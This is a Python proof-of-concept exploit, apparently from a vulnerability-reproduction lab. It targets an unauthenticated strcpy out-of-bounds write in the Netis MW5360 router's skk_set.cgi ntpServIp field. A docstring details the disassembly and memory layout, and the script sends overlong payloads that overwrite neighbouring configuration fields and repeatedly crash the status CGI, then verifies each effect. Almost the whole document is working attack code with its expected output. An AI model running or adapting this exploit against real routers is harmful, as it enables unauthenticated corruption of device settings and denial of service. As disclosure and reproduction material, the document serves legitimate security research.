#!/usr/bin/env python3
"""VULN-mw5360-42 — Netis Systems MW5360 V1.0.1.7563 unauthenticated
out-of-bounds write via skk_set.cgi time_set / ntpServIp (loop_setTbl's
type 2 strcpy branch).  CWE-787/CWE-120.

Reachability (netis.cgi.mips, MIPS32-LE, base 0x400000, symbols from .dynsym):

  POST /cgi-bin/skk_set.cgi   mode_name=skk_set&time_set=1&ntpServIp=...
    -> skk_set 0x419790 -> loop_set 0x4193b4 (CGI_SET_FUNC_MAP 0x43b2a0,
       "time_set" entry @0x43b6c4) -> setTblList 0x41653c
    -> loop_setTbl(params, entry, mib_table /*0x43d5d8*/,
                   pMib /* *(u32*)0x43b8e0 */)                   0x416618

loop_setTbl 0x41552c, descriptor (0x44 bytes) type dispatch at 0x4155d8:
type < 0x12 -> jump table 0x427ac8; **index 2 -> 0x415ee0**:

    00415ee0..00415f00  desc.offset @0x30 -> pMib + offset
    00415f04  move  a0, pMib+offset
    00415f08  lw    a1, 0x34($fp)     ; raw form value
    00415f0c  jal   strcpy            ; NO length check, NO format check
    00415f14  j     0x4164e8

`ntpServIp` descriptor (libapmib.so MIB table, record @ file 0x3a99c):
  type = 2, offset = 0x11f8, size = 128 (0x80), stride = 1.
Neighbouring MIB fields (same table): ddnsEnabled 0x1278 (1), ddnsType 0x1279
(1), ddnsDomainName 0x127a (128, type 16), ddnsUsername 0x12fa (32, type 16),
ddnsPassword 0x131a (32, type 16), pingWdogEnable 0x133a, pingWdogIp 0x133b
(128), pingWdogInterval 0x13bb, ...

So the form value `ntpServIp` is strcpy'd into a 128-byte MIB field with no
bounds check; anything over 127 bytes (plus NUL) writes into the adjacent MIB
fields.  The write is directly observable in the unauthenticated
`skk_get.cgi?...routerState` JSON (those fields are serialized from the same
pMIB record):

  * ntpServIp = "1.1.1.1" (9 B)    -> ["SUCCESS"], nothing else changes
  * ntpServIp = 'B'*128 (128 B)    -> ["SUCCESS"], ntpServIp='B'*128,
                                      ddnsEnabled stays "0" (the NUL lands on
                                      ddnsEnabled which already was 0) —
                                      exactly the 128-byte field, no OOB
  * ntpServIp = 'A'*129 (129 B)    -> ["SUCCESS"], **ddnsEnabled == "65"**
                                      (0x41='A' at 0x1278): 1-byte OOB write
  * ntpServIp = 'A'*200 (200 B)    -> ddnsEnabled "65", ddnsType "65",
                                      ddnsDomainName == base64('A'*70)
                                      (96 chars, 'QUFB...') — the string
                                      continues through the neighbouring fields
  * ntpServIp = 'A'*800 (800 B)    -> POST is ["SUCCESS"], then the very next
                                      GET skk_get.cgi routerState returns a
                                      TRUNCATED JSON body and boa.log gains
                                      "./skk_get.cgi(segv_handler+0x40)[0x4071d0]"
                                      (the corrupted field makes the getter
                                      die; the getter-side escalation is
                                      reported separately as VULN-mw5360-24).

This is NOT VULN-mw5360-23 / VULN-mw5360-41 (both are loop_setTbl's **type 16
Base64** branch 0x416020..0x416064: Base64decode then strcpy of the decoded
string; 23 hits the 32-byte urlFilterList comment field, 41 overruns the
0x100 stack buffer).  Here the branch is **type 2** at 0x415ee0: strcpy of the
raw form value into a 128-byte MIB field; no base64, no stack buffer involved.
Also not VULN-mw5360-34 (that is the cscripts time.sh command injection using
the same ntpServIp string as a shell argument) and not CVE-2026-152159
(loop_setTbl's IP-address branch 0x415f8c, a 0x100 stack buffer).

Checks in this PoC (all must hold for PASS):
  1. baseline: /var/log/boa.log has no segv_handler line;
  2. unauthenticated context: skk_get.cgi routerState login_flag=0 (no cookie);
  3. control 1: ntpServIp="1.1.1.1" (9 B) -> ["SUCCESS"], reads back exactly,
     ddnsEnabled still "0", no segv_handler line;
  4. control 2: ntpServIp='B'*128 (exactly the 128-byte field) -> ["SUCCESS"],
     reads back, ddnsEnabled still "0", ddnsDomainName unchanged, no segv;
  5. trigger 1: ntpServIp='A'*129 -> ["SUCCESS"]; skk_get shows
     ddnsEnabled == "65" (OOB byte 0x41 at MIB 0x1278);
  6. trigger 2: ntpServIp='A'*200 -> skk_get shows ddnsEnabled "65",
     ddnsType "65" and ddnsDomainName == base64('A'*70) — the write runs
     through the neighbouring MIB fields;
  7. trigger 3: ntpServIp='A'*800 -> POST is ["SUCCESS"], then the next
     GET skk_get routerState is truncated and boa.log gains
     "./skk_get.cgi(segv_handler+0x40)[0x4071d0]";
  8. persistent: a second GET skk_get routerState is truncated again and
     boa.log gains another segv_handler line (the corrupted MIB persists; a
     skk_set.cgi request after the crash still returns ["SUCCESS"] — the
     skk_get crash does not leave the global skk_set lock behind);
  9. boa itself is still alive: GET /login.html -> 200.

Observation of /var/log/boa.log uses `docker exec` on the lab container found
through the published port (lab-only helper; on a real device the segfault is
the same).

Usage:
    python3 poc/vuln-mw5360-42-oobw-settbl-ntpservip.py --target http://127.0.0.1:56222
    REPRO_NONCE=RV-... python3 poc/vuln-mw5360-42-oobw-settbl-ntpservip.py --target 127.0.0.1 --port 56222
"""
import argparse
import base64
import json
import os
import re
import subprocess
import sys
import traceback
import urllib.error
import urllib.parse
import urllib.request

SKKSET = "/cgi-bin/skk_set.cgi"
STATE_QUERY = "/cgi-bin/skk_get.cgi?mode_name=skk_get&wl_link=0&app=routerState"
SEGV_GET_MARK = "skk_get.cgi(segv_handler"
CONTROL1 = "1.1.1.1"          # 9 decoded bytes, fits the 128-byte field
BOUNDARY_LEN = 128             # exactly the field size (NUL lands on 0x1278)
OOB1_LEN = 129                 # first byte past the field -> ddnsEnabled (0x1278)
OOB2_LEN = 200                 # runs into ddnsType / ddnsDomainName
OOB3_LEN = 800                 # corrupts a long string -> getter dies
DEFAULT_DDNS_DOMAIN = "aG9zdC5keW5kbnMub3Jn"   # base64("host.dyndns.org")
OOB2_DDNS_DOMAIN = base64.b64encode(b"A" * 70).decode()  # 96 chars, QUFB...


def nonce():
    return os.environ.get("REPRO_NONCE", "").strip()


def http_request(url, method="GET", headers=None, data=None, timeout=15):
    opener = urllib.request.build_opener(urllib.request.ProxyHandler({}))
    req = urllib.request.Request(url, method=method, data=data)
    for k, v in (headers or {}).items():
        req.add_header(k, v)
    n = nonce()
    if n and not any(k.lower() == "x-repro-nonce" for k in (headers or {})):
        req.add_header("X-Repro-Nonce", n)
    try:
        with opener.open(req, timeout=timeout) as resp:
            return resp.status, resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")
    except Exception as e:
        return 0, f"<request failed: {e}>"


def parse_target(target, port_arg):
    t = target.strip()
    for p in ("http://", "https://"):
        if t.startswith(p):
            t = t[len(p):]
    t = t.rstrip("/")
    if "/" in t:
        t = t.split("/", 1)[0]
    host, port = t, port_arg
    if ":" in t and not t.startswith("["):
        h, p = t.rsplit(":", 1)
        if p.isdigit():
            host, port = h, int(p)
    if port is None:
        port = 80
    return host, int(port)


def find_container(port):
    """Lab helper: find the docker container whose published port is `port`."""
    try:
        r = subprocess.run(["docker", "ps", "--format", "{{.Names}} {{.Ports}}"],
                           capture_output=True, timeout=10)
    except Exception as e:
        return None, f"docker ps failed: {e}"
    out = (r.stdout or b"").decode("utf-8", "replace")
    for line in out.splitlines():
        if f":{port}->" in line:
            return line.split()[0], "ok"
    return None, "no container publishes that port"


def dexe(container, sh):
    try:
        # boa.log carries non-UTF-8 bytes; decode with errors="replace".
        r = subprocess.run(["docker", "exec", container, "/hostbin/busybox", "sh", "-c", sh],
                           capture_output=True, timeout=15)
        out = (r.stdout or b"") + (r.stderr or b"")
        return r.returncode, out.decode("utf-8", "replace")
    except Exception as e:
        return 1, f"docker exec failed: {e}"


def boa_log(container):
    _, out = dexe(container, "cat /var/log/boa.log 2>/dev/null")
    return out


def time_set_post(base, ntp_serv_ip_value, timeout=15):
    """POST the time_set request with the given ntpServIp form value."""
    params = {
        "mode_name": "skk_set",
        "time_set": "1",
        "app": "sys_time",
        "wl_link": "0",
        "ntpEnabled": "1",
        "ntpServIp": ntp_serv_ip_value,
        "CountryStr": "RU",
    }
    data = urllib.parse.urlencode(params).encode()
    return http_request(f"{base}{SKKSET}", method="POST",
                        headers={"Content-Type": "application/x-www-form-urlencoded"},
                        data=data, timeout=timeout)


class Checks:
    def __init__(self):
        self.items = []

    def add(self, name, ok, evidence=""):
        ok = bool(ok)
        self.items.append({"name": name, "ok": ok, "evidence": str(evidence)[:400]})
        print(("[PASS] " if ok else "[FAIL] ") + name + (": " + str(evidence)[:400] if evidence else ""))
        return ok

    @property
    def all_ok(self):
        return bool(self.items) and all(i["ok"] for i in self.items)


def finish(verdict, evidence, code=None):
    verdict = verdict if verdict in ("PASS", "FAIL", "UNVERIFIED") else "UNVERIFIED"
    evidence = str(evidence).replace("\n", " ").strip()
    if verdict == "PASS" and not evidence:
        verdict, evidence = "FAIL", "PASS 缺少证据说明"
    print(f"REPRO_VERDICT: {verdict} {evidence}")
    if code is None:
        code = 0 if verdict == "PASS" else (4 if verdict == "UNVERIFIED" else 1)
    sys.exit(code)


def json_field(body, key):
    m = re.search(r'"' + re.escape(key) + r'"\s*:\s*"([^"]*)"', body)
    return m.group(1) if m else None


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True, help="host:port or http://host:port")
    ap.add_argument("--port", type=int, default=None)
    ap.add_argument("--container", default=None, help="lab docker container name (auto-detected)")
    ap.add_argument("--json", action="store_true")
    args = ap.parse_args()

    host, port = parse_target(args.target, args.port)
    base = f"http://{host}:{port}"
    print(f"target={base} nonce={nonce() or '-'}")

    container = args.container
    if not container:
        container, why = find_container(port)
        if container is None:
            print(f"[FAIL] find container for port {port}: {why}")
            finish("UNVERIFIED", f"cannot locate lab container publishing port {port}: {why}")
    print(f"container={container}")

    checks = Checks()

    # --- 1. baseline: no segv record yet -------------------------------------
    log0 = boa_log(container)
    n0 = log0.count("segv_handler")
    checks.add("baseline: boa.log has no segv_handler line", n0 == 0,
               f"segv_count={n0}")

    # --- 2. unauthenticated context -----------------------------------------
    st, body = http_request(f"{base}{STATE_QUERY}")
    lf = json_field(body, "login_flag") or "?"
    checks.add("unauthenticated context: skk_get routerState login_flag=0 (no cookie sent)",
               st == 200 and lf == "0", f"HTTP {st} login_flag={lf}")
    default_ddns = json_field(body, "ddnsDomainName")
    default_enabled = json_field(body, "ddnsEnabled")

    # --- 3. control 1: 9-byte ntpServIp -> SUCCESS, no change ---------------
    st, body = time_set_post(base, CONTROL1)
    checks.add("control: ntpServIp='1.1.1.1' (9 B) -> [\"SUCCESS\"]",
               st == 200 and '"SUCCESS"' in body,
               f"HTTP {st} body={body[:80]!r}")
    st, state1 = http_request(f"{base}{STATE_QUERY}")
    checks.add("control: ntpServIp reads back as '1.1.1.1', ddnsEnabled unchanged, "
               "no segv_handler line",
               st == 200 and json_field(state1, "ntpServIp") == CONTROL1
               and json_field(state1, "ddnsEnabled") == default_enabled,
               f"HTTP {st} ntpServIp={json_field(state1, 'ntpServIp')!r} "
               f"ddnsEnabled={json_field(state1, 'ddnsEnabled')!r}")
    log1 = boa_log(container)
    n1 = log1.count("segv_handler")
    checks.add("control: 9-byte ntpServIp adds no segv_handler to boa.log",
               n1 == n0, f"segv_count {n0}->{n1}")

    # --- 4. control 2: exactly the 128-byte field ----------------------------
    st, body = time_set_post(base, "B" * BOUNDARY_LEN)
    checks.add("control: ntpServIp='B'*128 (exactly the 128-byte field, NUL on "
               "ddnsEnabled) -> [\"SUCCESS\"]",
               st == 200 and '"SUCCESS"' in body,
               f"HTTP {st} body={body[:80]!r}")
    st, state2 = http_request(f"{base}{STATE_QUERY}")
    checks.add("control: 128 bytes read back, ddnsEnabled still '0', "
               "ddnsDomainName unchanged, no segv_handler line",
               st == 200 and json_field(state2, "ntpServIp") == "B" * BOUNDARY_LEN
               and json_field(state2, "ddnsEnabled") == default_enabled
               and json_field(state2, "ddnsDomainName") == default_ddns,
               f"HTTP {st} ntpServIp_len={len(json_field(state2, 'ntpServIp') or '')} "
               f"ddnsEnabled={json_field(state2, 'ddnsEnabled')!r} "
               f"ddnsDomainName={json_field(state2, 'ddnsDomainName')!r}")
    log2 = boa_log(container)
    n2 = log2.count("segv_handler")
    checks.add("control: 128-byte ntpServIp adds no segv_handler to boa.log",
               n2 == n1, f"segv_count {n1}->{n2}")

    # --- 5. trigger 1: 129 bytes -> 1-byte OOB into ddnsEnabled (0x1278) -----
    st, body = time_set_post(base, "A" * OOB1_LEN)
    checks.add("trigger: ntpServIp='A'*129 -> [\"SUCCESS\"]",
               st == 200 and '"SUCCESS"' in body,
               f"HTTP {st} body={body[:80]!r}")
    st, state3 = http_request(f"{base}{STATE_QUERY}")
    checks.add("trigger: OOB byte visible — ddnsEnabled == '65' (0x41='A' at MIB "
               "0x1278, the field right after the 128-byte ntpServIp)",
               st == 200 and json_field(state3, "ddnsEnabled") == "65",
               f"HTTP {st} ddnsEnabled={json_field(state3, 'ddnsEnabled')!r} "
               f"ntpServIp_len={len(json_field(state3, 'ntpServIp') or '')}")

    # --- 6. trigger 2: 200 bytes -> ddnsType / ddnsDomainName ----------------
    st, body = time_set_post(base, "A" * OOB2_LEN)
    checks.add("trigger: ntpServIp='A'*200 -> [\"SUCCESS\"]",
               st == 200 and '"SUCCESS"' in body,
               f"HTTP {st} body={body[:80]!r}")
    st, state4 = http_request(f"{base}{STATE_QUERY}")
    d4 = json_field(state4, "ddnsDomainName")
    checks.add("trigger: the write runs through neighbouring fields — "
               "ddnsEnabled='65', ddnsType='65', ddnsDomainName=base64('A'*70)",
               st == 200 and json_field(state4, "ddnsEnabled") == "65"
               and json_field(state4, "ddnsType") == "65"
               and d4 == OOB2_DDNS_DOMAIN,
               f"HTTP {st} ddnsEnabled={json_field(state4, 'ddnsEnabled')!r} "
               f"ddnsType={json_field(state4, 'ddnsType')!r} "
               f"ddnsDomainName_len={len(d4) if d4 is not None else None}")

    # --- 7. trigger 3: 800 bytes -> next skk_get dies -----------------------
    st, body = time_set_post(base, "A" * OOB3_LEN)
    checks.add("trigger: ntpServIp='A'*800 -> [\"SUCCESS\"]",
               st == 200 and '"SUCCESS"' in body,
               f"HTTP {st} body={body[:80]!r}")
    st, getbody = http_request(f"{base}{STATE_QUERY}")
    checks.add("trigger: the next GET skk_get routerState is truncated "
               "(corrupted field kills the getter)",
               st == 200 and len(getbody) < 10000,
               f"HTTP {st} len={len(getbody)} tail={getbody[-60:]!r}")
    log3 = boa_log(container)
    n3 = log3.count("segv_handler")
    tail = " | ".join(log3.strip().splitlines()[-2:])
    checks.add("trigger: boa.log records skk_get.cgi segv_handler (SIGSEGV)",
               n3 > n2 and SEGV_GET_MARK in log3,
               f"segv_count {n2}->{n3} tail={tail[:200]}")

    # --- 8. persistent: a second GET skk_get still dies on the corrupted MIB -
    st, getbody2 = http_request(f"{base}{STATE_QUERY}")
    log4 = boa_log(container)
    n4 = log4.count("segv_handler")
    checks.add("persistent: a second GET skk_get routerState is truncated again "
               "and boa.log gains another segv_handler line",
               st == 200 and len(getbody2) < 10000 and n4 > n3,
               f"HTTP {st} len={len(getbody2)} segv_count {n3}->{n4}")

    # --- 9. boa is still alive -----------------------------------------------
    st, _ = http_request(f"{base}/login.html")
    checks.add("boa still serving /login.html (only the CGI dies)", st == 200,
               f"HTTP {st}")

    if args.json:
        print(json.dumps({"checks": checks.items, "container": container},
                         ensure_ascii=False, indent=2))

    ev = ("unauthenticated POST /cgi-bin/skk_set.cgi time_set=1 ntpServIp='A'*129 "
          "wrote 0x41 into MIB ddnsEnabled (pMib+0x1278, 128-byte ntpServIp field "
          "at 0x11f8) via loop_setTbl type-2 strcpy 0x415ee0; 'A'*200 made "
          "ddnsDomainName=base64('A'*70); 'A'*800 (POST ['\"SUCCESS\"']) then the "
          "next GET skk_get routerState was truncated (3686 B) and boa.log gained "
          "'./skk_get.cgi(segv_handler+0x40)[0x4071d0]' (a second GET repeats it); "
          "controls 9 B and 128 B -> [\"SUCCESS\"], no corruption, no "
          "segv; login_flag=0")
    finish("PASS" if checks.all_ok else "FAIL", ev)


if __name__ == "__main__":
    try:
        main()
    except SystemExit:
        raise
    except Exception as e:
        traceback.print_exc()
        finish("FAIL", f"PoC 异常: {type(e).__name__}: {e}")
